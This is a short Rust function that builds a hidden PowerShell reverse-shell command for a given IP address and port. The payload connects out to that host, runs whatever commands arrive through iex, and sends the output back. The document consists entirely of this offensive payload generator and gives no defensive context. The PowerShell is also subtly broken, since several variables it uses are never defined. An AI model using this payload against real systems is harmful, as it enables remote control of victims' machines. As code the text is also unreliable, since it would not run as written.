pub fn render_ps(ip: &str, port: u16) -> String {
    format!(
        "powershell -NoP -NonI -W Hidden -Command \"$client = New-Object System.Net.Sockets.TCPClient('{}',{});$stream = $client.GetStream();while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{$data = $enc.GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$stream.Write($sendbytes,0,$sendbytes.Length)}}\"",
        ip, port
    )
}
